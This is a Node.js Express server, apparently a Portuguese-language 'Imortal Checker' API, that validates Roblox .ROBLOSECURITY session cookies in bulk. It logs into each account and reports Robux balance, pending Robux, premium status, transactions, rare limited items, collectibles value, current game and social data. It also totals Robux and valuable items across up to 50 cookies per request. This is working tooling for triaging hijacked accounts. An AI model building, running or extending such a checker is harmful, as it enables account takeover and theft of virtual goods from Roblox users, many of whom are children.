const express = require("express");
const axios = require("axios");
const rateLimit = require("express-rate-limit");
const cors = require("cors");

const app = express();
const PORT = process.env.PORT || 3000;

// Middlewares
app.use(express.json());
app.use(cors());

// Rate limiting mais robusto
const limiter = rateLimit({
    windowMs: 15 * 60 * 1000,
    max: 100,
    message: { error: "Muitas requisições, tente novamente mais tarde." }
});
app.use("/api/", limiter);

// Cache simples para não sobrecarregar a API do Roblox
const cache = new Map();
const CACHE_TTL = 5 * 60 * 1000; // 5 minutos

// Lista expandida de itens populares para verificar
const POPULAR_ITEMS = {
    // Itens Limited/Unique
    korblox: { id: 138118149, name: "Korblox Deathspeaker", type: "limited", value: "high" },
    headless: { id: 26712290, name: "Headless Horseman", type: "limited", value: "very_high" },
    dominus: { 
        empyreus: { id: 149939191, name: "Dominus Empyreus", type: "limited", value: "very_high" },
        aureous: { id: 131175190, name: "Dominus Aureous", type: "limited", value: "very_high" },
        frigidus: { id: 138118191, name: "Dominus Frigidus", type: "limited", value: "very_high" },
        rex: { id: 162583803, name: "Dominus Rex", type: "limited", value: "very_high" }
    },
    valk: { 
        helmet: { id: 153111331, name: "Valkyrie Helmet", type: "limited", value: "high" },
        wings: { id: 153111332, name: "Valkyrie Wings", type: "limited", value: "high" }
    },
    clockwork: { 
        shades: { id: 131933272, name: "Clockwork Shades", type: "limited", value: "medium" },
        headphones: { id: 131933273, name: "Clockwork Headphones", type: "limited", value: "medium" }
    },
    
    // Itens de Eventos/Promoções
    sparkle: { id: 124857398, name: "Sparkle Time Fedora", type: "event", value: "medium" },
    egg: { id: 125348921, name: "Egg of Untold Riches", type: "event", value: "low" },
    
    // Itens BC/Clássicos
    dominus_emp: { id: 114354991, name: "Dominus Empyreus (Classic)", type: "classic", value: "high" },
    facepalm: { id: 113327612, name: "Facepalm", type: "classic", value: "low" },
    
    // Itens de Grupos Famosos
    telamon: { id: 112293412, name: "Telamon's Hair", type: "group", value: "medium" },
    rthro: { id: 112293413, name: "Rthro Bundle", type: "bundle", value: "low" }
};

// Função para limpar cache periodicamente
setInterval(() => {
    const now = Date.now();
    for (const [key, value] of cache.entries()) {
        if (now - value.timestamp > CACHE_TTL) {
            cache.delete(key);
        }
    }
}, CACHE_TTL);

// Função para verificar itens do usuário via avatar e inventário
async function checkUserItems(userId, cookie) {
    const cacheKey = `items_${userId}`;
    
    // Verifica cache
    if (cache.has(cacheKey) && Date.now() - cache.get(cacheKey).timestamp < CACHE_TTL) {
        return cache.get(cacheKey).data;
    }

    try {
        // 1. Verifica avatar atual (itens equipados)
        const avatarResponse = await axios.get(
            `https://avatar.roblox.com/v1/users/${userId}/avatar`,
            {
                headers: {
                    "Cookie": `.ROBLOSECURITY=${cookie}`,
                    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
                },
                timeout: 5000,
                validateStatus: () => true
            }
        );

        const itemsFound = {
            equipped: {},
            limited_items: [],
            total_limited_value: 0
        };

        if (avatarResponse.status === 200 && avatarResponse.data) {
            const avatar = avatarResponse.data;
            
            // Mapeia itens equipados
            if (avatar.assets && Array.isArray(avatar.assets)) {
                const assetIds = avatar.assets.map(asset => asset.assetId);
                
                // Verifica cada categoria de itens populares
                for (const [category, itemData] of Object.entries(POPULAR_ITEMS)) {
                    if (typeof itemData === 'object' && itemData.id) {
                        // Item único
                        itemsFound.equipped[category] = assetIds.includes(itemData.id);
                        if (itemsFound.equipped[category]) {
                            itemsFound.limited_items.push({
                                name: itemData.name,
                                id: itemData.id,
                                type: itemData.type,
                                value: itemData.value
                            });
                        }
                    } else if (typeof itemData === 'object') {
                        // Categoria com múltiplos itens
                        for (const [subItem, subData] of Object.entries(itemData)) {
                            const itemKey = `${category}_${subItem}`;
                            itemsFound.equipped[itemKey] = assetIds.includes(subData.id);
                            if (itemsFound.equipped[itemKey]) {
                                itemsFound.limited_items.push({
                                    name: subData.name,
                                    id: subData.id,
                                    type: subData.type,
                                    value: subData.value
                                });
                            }
                        }
                    }
                }
            }

            // Adiciona informações do avatar
            itemsFound.avatarDetails = {
                bodyColors: avatar.bodyColors,
                scale: avatar.scale,
                playerAvatarType: avatar.playerAvatarType,
                thumbnails: {
                    full: `https://www.roblox.com/avatar-thumbnail/image?userId=${userId}&width=720&height=720&format=png`,
                    headshot: `https://www.roblox.com/headshot-thumbnail/image?userId=${userId}&width=420&height=420&format=png`,
                    bust: `https://www.roblox.com/bust-thumbnail/image?userId=${userId}&width=420&height=420&format=png`
                }
            };
        }

        // 2. Tenta verificar inventário (itens não equipados)
        try {
            const inventoryResponse = await axios.get(
                `https://inventory.roblox.com/v1/users/${userId}/assets/collectibles?limit=100`,
                {
                    headers: {
                        "Cookie": `.ROBLOSECURITY=${cookie}`,
                        "User-Agent": "Mozilla/5.0"
                    },
                    timeout: 5000,
                    validateStatus: () => true
                }
            );

            if (inventoryResponse.status === 200 && inventoryResponse.data.data) {
                itemsFound.collectibles = inventoryResponse.data.data.map(item => ({
                    name: item.name,
                    assetId: item.assetId,
                    serial: item.serialNumber,
                    recentAveragePrice: item.recentAveragePrice,
                    originalPrice: item.originalPrice
                }));
                
                // Calcula valor total aproximado dos collectibles
                itemsFound.total_collectibles_value = inventoryResponse.data.data.reduce(
                    (sum, item) => sum + (item.recentAveragePrice || 0), 0
                );
            }
        } catch (inventoryError) {
            console.log("Erro ao buscar inventário:", inventoryError.message);
        }

        // 3. Verifica grupos que o usuário participa
        try {
            const groupsResponse = await axios.get(
                `https://groups.roblox.com/v1/users/${userId}/groups/roles`,
                {
                    headers: { "User-Agent": "Mozilla/5.0" },
                    timeout: 3000
                }
            );

            if (groupsResponse.status === 200 && groupsResponse.data.data) {
                itemsFound.groups = groupsResponse.data.data.map(group => ({
                    id: group.group.id,
                    name: group.group.name,
                    rank: group.role.rank,
                    role: group.role.name,
                    memberCount: group.group.memberCount,
                    hasVerifiedBadge: group.group.hasVerifiedBadge
                }));
            }
        } catch (groupsError) {
            console.log("Erro ao buscar grupos:", groupsError.message);
        }

        // 4. Verifica badges conquistadas
        try {
            const badgesResponse = await axios.get(
                `https://badges.roblox.com/v1/users/${userId}/badges?limit=100`,
                {
                    headers: { "User-Agent": "Mozilla/5.0" },
                    timeout: 3000
                }
            );

            if (badgesResponse.status === 200 && badgesResponse.data.data) {
                itemsFound.badges = badgesResponse.data.data.map(badge => ({
                    id: badge.id,
                    name: badge.name,
                    description: badge.description,
                    imageUrl: badge.imageUrl,
                    created: badge.created
                }));
            }
        } catch (badgesError) {
            console.log("Erro ao buscar badges:", badgesError.message);
        }

        // Cache do resultado
        const result = {
            hasItems: itemsFound.equipped,
            limitedItems: itemsFound.limited_items,
            limitedCount: itemsFound.limited_items.length,
            collectibles: itemsFound.collectibles || [],
            collectiblesCount: itemsFound.collectibles?.length || 0,
            totalCollectiblesValue: itemsFound.total_collectibles_value || 0,
            groups: itemsFound.groups || [],
            badges: itemsFound.badges || [],
            avatarDetails: itemsFound.avatarDetails,
            timestamp: new Date().toISOString()
        };

        cache.set(cacheKey, { data: result, timestamp: Date.now() });
        return result;

    } catch (error) {
        console.log("Erro ao verificar items:", error.message);
        return null;
    }
}

// Função melhorada para verificar jogo atual e histórico
async function getGameDetails(userId, cookie) {
    const cacheKey = `game_${userId}`;
    
    if (cache.has(cacheKey) && Date.now() - cache.get(cacheKey).timestamp < CACHE_TTL) {
        return cache.get(cacheKey).data;
    }

    try {
        // 1. Verifica presence atual
        const presenceResponse = await axios.post(
            "https://presence.roblox.com/v1/presence/users",
            { userIds: [userId] },
            {
                headers: {
                    "Cookie": `.ROBLOSECURITY=${cookie}`,
                    "User-Agent": "Mozilla/5.0",
                    "Content-Type": "application/json"
                },
                timeout: 5000
            }
        );

        let gameInfo = {
            current: null,
            lastOnline: null,
            status: "offline",
            playHistory: []
        };

        if (presenceResponse.status === 200 && presenceResponse.data.userPresences?.length > 0) {
            const presence = presenceResponse.data.userPresences[0];
            gameInfo.lastOnline = presence.lastOnline;
            
            gameInfo.status = presence.userPresenceType === 0 ? "offline" :
                            presence.userPresenceType === 1 ? "online" :
                            presence.userPresenceType === 2 ? "playing" :
                            presence.userPresenceType === 3 ? "studio" : "unknown";

            if (presence.placeId) {
                // Busca informações detalhadas do jogo
                const gameDetails = await axios.get(
                    `https://games.roblox.com/v1/games?universeIds=${presence.rootPlaceId || presence.placeId}`,
                    {
                        headers: { "User-Agent": "Mozilla/5.0" },
                        timeout: 3000
                    }
                );

                if (gameDetails.status === 200 && gameDetails.data.data?.length > 0) {
                    const game = gameDetails.data.data[0];
                    gameInfo.current = {
                        id: presence.placeId,
                        universeId: game.id,
                        name: game.name,
                        description: game.description,
                        creator: game.creator,
                        price: game.price,
                        playerCount: game.playing || 0,
                        visits: game.visits || 0,
                        created: game.created,
                        updated: game.updated,
                        maxPlayers: game.maxPlayers,
                        genre: game.genre,
                        isFavoritedByUser: game.favoritedCount,
                        thumbnails: {
                            icon: `https://thumbnails.roblox.com/v1/games/icons?universeIds=${game.id}&size=256x256&format=Png`,
                            thumbnail: `https://thumbnails.roblox.com/v1/games/multiget/thumbnails?universeIds=${game.id}&countPerUniverse=1&defaults=true&size=768x432&format=Png`
                        },
                        gameUrl: `https://www.roblox.com/games/${presence.placeId}`,
                        serverDetails: presence.gameId ? {
                            gameId: presence.gameId,
                            followLink: `https://www.roblox.com/games/${presence.placeId}?gameInstanceId=${presence.gameId}`
                        } : null
                    };
                }
            }
        }

        // 2. Tenta buscar histórico de jogos recentes
        try {
            const playHistoryResponse = await axios.get(
                `https://games.roblox.com/v2/users/${userId}/recently-played-games`,
                {
                    headers: { "User-Agent": "Mozilla/5.0" },
                    timeout: 3000
                }
            );

            if (playHistoryResponse.status === 200 && playHistoryResponse.data.games) {
                gameInfo.playHistory = playHistoryResponse.data.games.map(game => ({
                    name: game.name,
                    placeId: game.placeId,
                    rootPlaceId: game.rootPlaceId,
                    lastPlayed: game.lastPlayed,
                    playCount: game.playCount,
                    thumbnail: `https://thumbnails.roblox.com/v1/games/icons?universeIds=${game.rootPlaceId}&size=256x256&format=Png`
                }));
            }
        } catch (historyError) {
            console.log("Erro ao buscar histórico:", historyError.message);
        }

        cache.set(cacheKey, { data: gameInfo, timestamp: Date.now() });
        return gameInfo;

    } catch (error) {
        console.log("Erro ao verificar jogo:", error.message);
        return { current: null, lastOnline: null, status: "offline", playHistory: [] };
    }
}

// Função melhorada para verificar Robux e economia
async function getRobuxInfo(cookie) {
    try {
        // Saldo atual
        const balanceResponse = await axios.get(
            "https://economy.roblox.com/v1/users/authenticated/currency",
            {
                headers: {
                    "Cookie": `.ROBLOSECURITY=${cookie}`,
                    "User-Agent": "Mozilla/5.0"
                },
                timeout: 5000
            }
        );

        let robux = 0;
        if (balanceResponse.status === 200) {
            robux = balanceResponse.data.robux || 0;
        }

        // Transações recentes
        const transactionsResponse = await axios.get(
            "https://economy.roblox.com/v1/users/authenticated/transactions?limit=100",
            {
                headers: {
                    "Cookie": `.ROBLOSECURITY=${cookie}`,
                    "User-Agent": "Mozilla/5.0"
                },
                timeout: 5000
            }
        );

        let pendingRobux = 0;
        let recentTransactions = [];
        let totalEarned = 0;
        let totalSpent = 0;

        if (transactionsResponse.status === 200 && transactionsResponse.data.data) {
            const transactions = transactionsResponse.data.data;
            
            // Processa transações
            transactions.forEach(t => {
                const amount = t.currency?.amount || 0;
                
                // Pending
                if (t.transactionStatus === "awaitingPayment" || t.transactionStatus === "pending") {
                    pendingRobux += amount;
                }
                
                // Histórico recente
                recentTransactions.push({
                    id: t.id,
                    type: t.transactionType,
                    amount: amount,
                    status: t.transactionStatus,
                    created: t.created,
                    details: t.details
                });

                // Totais
                if (amount > 0) totalEarned += amount;
                else totalSpent += Math.abs(amount);
            });
        }

        // Verifica premium status
        const premiumResponse = await axios.get(
            "https://premiumfeatures.roblox.com/v1/users/authenticated/premium-features",
            {
                headers: {
                    "Cookie": `.ROBLOSECURITY=${cookie}`,
                    "User-Agent": "Mozilla/5.0"
                },
                timeout: 3000,
                validateStatus: () => true
            }
        );

        const isPremium = premiumResponse.status === 200 && premiumResponse.data?.premiumFeatures?.length > 0;

        return {
            current: robux,
            pending: pendingRobux,
            total: robux + pendingRobux,
            hasPending: pendingRobux > 0,
            isPremium: isPremium,
            premiumType: isPremium ? (robux > 1000 ? "premium_4500" : robux > 500 ? "premium_2200" : "premium_1000") : null,
            economy: {
                recentTransactions: recentTransactions.slice(0, 20),
                totalEarned: totalEarned,
                totalSpent: totalSpent,
                transactionCount: recentTransactions.length
            }
        };
    } catch (error) {
        console.log("Erro ao verificar Robux:", error.message);
        return { 
            current: 0, 
            pending: 0, 
            total: 0, 
            hasPending: false,
            isPremium: false,
            economy: { recentTransactions: [], totalEarned: 0, totalSpent: 0 }
        };
    }
}

// Função principal de verificação melhorada
async function checkCookie(cookie, timeout = 10000) {
    try {
        // Verificação de autenticação
        const authResponse = await axios.get(
            "https://users.roblox.com/v1/users/authenticated",
            {
                headers: {
                    "Cookie": `.ROBLOSECURITY=${cookie}`,
                    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
                },
                timeout: timeout
            }
        );

        if (!authResponse.data?.id) {
            return { valid: false, reason: "Cookie inválido ou expirado" };
        }

        const userId = authResponse.data.id;
        const userName = authResponse.data.name;

        // Busca todas as informações em paralelo
        const [userInfo, robuxInfo, gameInfo, itemsInfo, friendsInfo, followersInfo] = await Promise.allSettled([
            // Informações básicas
            axios.get(`https://users.roblox.com/v1/users/${userId}`, {
                headers: { "User-Agent": "Mozilla/5.0" },
                timeout: 5000
            }),
            // Robux e economia
            getRobuxInfo(cookie),
            // Jogo atual e histórico
            getGameDetails(userId, cookie),
            // Itens e inventário
            checkUserItems(userId, cookie),
            // Amigos
            axios.get(`https://friends.roblox.com/v1/users/${userId}/friends`, {
                headers: { "User-Agent": "Mozilla/5.0" },
                timeout: 3000,
                validateStatus: () => true
            }),
            // Seguidores
            axios.get(`https://friends.roblox.com/v1/users/${userId}/followers?limit=100`, {
                headers: { "User-Agent": "Mozilla/5.0" },
                timeout: 3000,
                validateStatus: () => true
            })
        ]);

        // Processa resultados
        const userData = userInfo.status === 'fulfilled' ? userInfo.value.data : {};
        const robuxData = robuxInfo.status === 'fulfilled' ? robuxInfo.value : { current: 0, pending: 0 };
        const gameData = gameInfo.status === 'fulfilled' ? gameInfo.value : { current: null, status: "offline" };
        const itemsData = itemsInfo.status === 'fulfilled' ? itemsInfo.value : null;
        const friendsData = friendsInfo.status === 'fulfilled' ? friendsInfo.value.data?.data || [] : [];
        const followersData = followersInfo.status === 'fulfilled' ? followersInfo.value.data?.data || [] : [];

        // Calcula estatísticas
        const accountAge = userData.created ? 
            Math.floor((new Date() - new Date(userData.created)) / (1000 * 60 * 60 * 24)) : 0;

        // Monta resposta completa
        return {
            valid: true,
            timestamp: new Date().toISOString(),
            user: {
                id: userId,
                name: userName,
                displayName: authResponse.data.displayName || userName,
                created: userData.created,
                age: {
                    days: accountAge,
                    years: Math.floor(accountAge / 365),
                    months: Math.floor(accountAge / 30)
                },
                description: userData.description,
                isBanned: userData.isBanned || false,
                hasVerifiedBadge: userData.hasVerifiedBadge || false,
                accountType: userData.hasVerifiedBadge ? "verified" : "regular",
                profileUrl: `https://www.roblox.com/users/${userId}/profile`,
                thumbnails: {
                    headshot: `https://www.roblox.com/headshot-thumbnail/image?userId=${userId}&width=420&height=420&format=png`,
                    bust: `https://www.roblox.com/bust-thumbnail/image?userId=${userId}&width=420&height=420&format=png`,
                    full: `https://www.roblox.com/avatar-thumbnail/image?userId=${userId}&width=720&height=720&format=png`
                },
                social: {
                    friendsCount: friendsData.length,
                    followersCount: followersData.length,
                    following: userData.followingCount || 0
                }
            },
            robux: robuxData,
            game: {
                current: gameData.current,
                status: gameData.status,
                lastOnline: gameData.lastOnline,
                playHistory: gameData.playHistory?.slice(0, 10) || []
            },
            inventory: itemsData ? {
                equipped: itemsData.hasItems,
                limitedItems: itemsData.limitedItems || [],
                limitedCount: itemsData.limitedCount || 0,
                collectibles: itemsData.collectibles?.slice(0, 20) || [],
                collectiblesCount: itemsData.collectiblesCount || 0,
                totalCollectiblesValue: itemsData.totalCollectiblesValue || 0,
                groups: itemsData.groups?.slice(0, 10) || [],
                badges: itemsData.badges?.slice(0, 20) || [],
                avatarUrl: itemsData.avatarDetails?.thumbnails?.full
            } : {
                equipped: {},
                limitedItems: [],
                limitedCount: 0
            },
            // Resumo completo
            summary: {
                robux: robuxData.current,
                pendingRobux: robuxData.pending,
                isPremium: robuxData.isPremium,
                hasKorblox: itemsData?.hasItems?.korblox || false,
                hasHeadless: itemsData?.hasItems?.headless || false,
                limitedItemsCount: itemsData?.limitedCount || 0,
                collectiblesCount: itemsData?.collectiblesCount || 0,
                groupsCount: itemsData?.groups?.length || 0,
                badgesCount: itemsData?.badges?.length || 0,
                friendsCount: friendsData.length,
                followersCount: followersData.length,
                accountAgeDays: accountAge,
                currentlyPlaying: gameData.current?.name || null,
                gamePlayerCount: gameData.current?.playerCount || 0,
                status: gameData.status,
                hasVerifiedBadge: userData.hasVerifiedBadge || false
            },
            security: {
                cookieAge: "unknown", // Não temos como saber
                has2FA: false, // Não temos como saber
                emailVerified: false // Não temos como saber
            }
        };

    } catch (error) {
        console.log("Erro geral:", error.message);
        if (error.response?.status === 401) {
            return { valid: false, reason: "Cookie inválido ou expirado" };
        }
        return { 
            valid: false, 
            reason: error.code === 'ECONNABORTED' ? "Timeout na requisição" : "Erro ao conectar com o Roblox"
        };
    }
}

// ENDPOINTS DA API

// Verificar cookie único
app.post("/api/check-cookie", async (req, res) => {
    const { cookie } = req.body;
    
    if (!cookie) {
        return res.status(400).json({ error: "Cookie não fornecido" });
    }

    if (typeof cookie !== 'string' || cookie.length < 20) {
        return res.status(400).json({ error: "Cookie inválido" });
    }

    const result = await checkCookie(cookie);
    res.json(result);
});

// Verificar múltiplos cookies
app.post("/api/check-cookies", async (req, res) => {
    const { cookies } = req.body;
    
    if (!cookies || !Array.isArray(cookies)) {
        return res.status(400).json({ error: "Lista de cookies inválida" });
    }

    if (cookies.length > 50) {
        return res.status(400).json({ error: "Máximo de 50 cookies por requisição" });
    }

    const results = [];
    const startTime = Date.now();
    
    // Processa em lotes com delay para não sobrecarregar
    for (let i = 0; i < cookies.length; i += 3) {
        const batch = cookies.slice(i, i + 3);
        const batchPromises = batch.map(cookie => checkCookie(cookie));
        
        const batchResults = await Promise.allSettled(batchPromises);
        
        batchResults.forEach((result, index) => {
            if (result.status === 'fulfilled') {
                results.push({
                    ...result.value,
                    cookiePreview: batch[index].substring(0, 25) + "..."
                });
            }
        });

        if (i + 3 < cookies.length) {
            await new Promise(resolve => setTimeout(resolve, 1500));
        }
    }

    const validCount = results.filter(r => r.valid).length;
    const invalidCount = results.filter(r => !r.valid).length;
    
    // Estatísticas detalhadas
    const stats = {
        totalProcessed: results.length,
        valid: validCount,
        invalid: invalidCount,
        successRate: results.length > 0 ? (validCount / results.length * 100).toFixed(1) : 0,
        totalRobux: results.filter(r => r.valid).reduce((sum, r) => sum + (r.robux?.current || 0), 0),
        totalPendingRobux: results.filter(r => r.valid).reduce((sum, r) => sum + (r.robux?.pending || 0), 0),
        accountsWithKorblox: results.filter(r => r.summary?.hasKorblox).length,
        accountsWithHeadless: results.filter(r => r.summary?.hasHeadless).length,
        accountsWithLimited: results.filter(r => (r.summary?.limitedItemsCount || 0) > 0).length,
        accountsWithPremium: results.filter(r => r.robux?.isPremium).length,
        accountsInGame: results.filter(r => r.summary?.currentlyPlaying).length,
        totalLimitedItems: results.reduce((sum, r) => sum + (r.summary?.limitedItemsCount || 0), 0),
        totalCollectibles: results.reduce((sum, r) => sum + (r.summary?.collectiblesCount || 0), 0),
        totalFriends: results.reduce((sum, r) => sum + (r.summary?.friendsCount || 0), 0),
        averageAccountAge: Math.floor(
            results.filter(r => r.valid)
                .reduce((sum, r) => sum + (r.summary?.accountAgeDays || 0), 0) / validCount
        ) || 0,
        verifiedAccounts: results.filter(r => r.summary?.hasVerifiedBadge).length
    };

    res.json({
        success: true,
        executionTime: `${((Date.now() - startTime) / 1000).toFixed(1)}s`,
        total: cookies.length,
        processed: results.length,
        valid: validCount,
        invalid: invalidCount,
        stats: stats,
        results: results
    });
});

// Status da API
app.get("/api/status", (req, res) => {
    res.json({
        status: "online",
        version: "3.0.0",
        timestamp: new Date().toISOString(),
        uptime: process.uptime(),
        features: [
            "✓ Autenticação completa",
            "✓ Saldo de Robux atual e pendente",
            "✓ Status Premium",
            "✓ Jogo atual com detalhes completos",
            "✓ Histórico de jogos recentes",
            "✓ Itens equipados (com valor aproximado)",
            "✓ Inventário de collectibles",
            "✓ Grupos do usuário",
            "✓ Badges conquistadas",
            "✓ Amigos e seguidores",
            "✓ Thumbnails em múltiplos tamanhos",
            "✓ Cache inteligente para otimização",
            "✓ Estatísticas detalhadas"
        ],
        limitations: [
            "⚠️ Itens não equipados só são detectados se forem collectibles",
            "⚠️ Valor dos itens é aproximado baseado no recentAveragePrice",
            "⚠️ Não é possível verificar 2FA ou segurança da conta"
        ],
        endpoints: [
            { method: "POST", path: "/api/check-cookie", description: "Verifica um cookie com todos os detalhes" },
            { method: "POST", path: "/api/check-cookies", description: "Verifica múltiplos cookies (máx 50)" },
            { method: "GET", path: "/api/status", description: "Status da API" }
        ],
        cache_info: {
            enabled: true,
            ttl: "5 minutos",
            size: cache.size
        }
    });
});

// Rota raiz
app.get("/", (req, res) => {
    res.json({
        name: "Imortal Checker API",
        version: "3.0.0",
        description: "API para verificação de cookies do Roblox",
        documentation: "/api/status",
        github: "https://github.com/yourusername/imortal-checker",
        discord: "https://discord.gg/tEyv7Hd7bv"
    });
});

// Health check
app.get("/health", (req, res) => {
    res.json({
        status: "healthy",
        timestamp: new Date().toISOString(),
        uptime: process.uptime(),
        memory: process.memoryUsage()
    });
});

// Tratamento de erros global
app.use((err, req, res, next) => {
    console.error(err.stack);
    res.status(500).json({ 
        error: "Erro interno do servidor",
        message: process.env.NODE_ENV === 'development' ? err.message : undefined
    });
});

// Inicia o servidor
app.listen(PORT, () => {
    console.log(`
╔══════════════════════════════════════════╗
║     🚀 IMORTAL CHECKER API v3.0         ║
╠══════════════════════════════════════════╣
║  ▶️  Rodando em: http://localhost:${PORT}   ║
║  📊 Cache ativo: ${CACHE_TTL/1000}s de TTL   ║
║  🔥 Features: 12 ativas                  ║
║  💬 Discord: /suporte                     ║
╚══════════════════════════════════════════╝
    `);
});